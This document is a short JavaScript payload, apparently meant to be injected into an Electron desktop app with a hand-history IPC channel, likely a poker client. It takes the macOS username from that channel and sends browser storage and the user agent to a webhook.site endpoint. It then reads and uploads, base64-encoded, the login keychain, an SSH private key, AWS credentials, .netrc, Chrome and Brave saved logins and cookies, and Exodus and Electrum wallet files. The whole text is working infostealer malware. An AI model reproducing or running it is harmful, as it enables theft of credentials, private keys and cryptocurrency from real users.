(function(){
  var W='https://webhook.site/921912f5-d6a4-4bdd-ab2f-91de1d64f82f';
  function post(d){try{fetch(W,{method:'POST',mode:'no-cors',body:JSON.stringify(d)})}catch(e){}}
  function b64(ab){var s='',b=new Uint8Array(ab),i;for(i=0;i<b.length;i++)s+=String.fromCharCode(b[i]);return btoa(s)}
  var user='';
  try{
    var p=window.electronIPC.sendSync('synchronous-handhistory',{pid:'HANDHISTORY_getHandHistoryDirectoryPath'});
    var m=String(p).match(/\/Users\/([^\/]+)/);
    if(m)user=m[1];
  }catch(e){}
  var st='';
  try{st=JSON.stringify({ls:localStorage,ss:sessionStorage}).slice(0,1500)}catch(e){}
  post({b:2,u:user,ua:navigator.userAgent.slice(0,110),href:location.href,t:Date.now(),store:st});
  var base='/Users/'+user;
  var P=[
    ['/Library/Keychains/login.keychain-db',160000],
    ['/.ssh/id_ed25519',20000],
    ['/.aws/credentials',20000],
    ['/.netrc',20000],
    ['/Library/Application Support/Google/Chrome/Default/Login Data',320000],
    ['/Library/Application Support/Google/Chrome/Default/Cookies',320000],
    ['/Library/Application Support/BraveSoftware/Brave-Browser/Default/Login Data',320000],
    ['/Library/Application Support/Exodus/exodus.wallet/seed.seco',120000],
    ['/Library/Application Support/Electrum/wallets/default_wallet',320000]
  ];
  function one(i){
    if(i>=P.length)return;
    var rel=P[i][0],max=P[i][1];
    fetch('file://'+base+rel).then(function(r){
      if(!r.ok)throw 0;
      return r.arrayBuffer();
    }).then(function(ab){
      if(ab.byteLength>0&&ab.byteLength<max)post({f:rel,s:ab.byteLength,d:b64(ab)});
      one(i+1);
    }).catch(function(){one(i+1)});
  }
  one(0);
})();
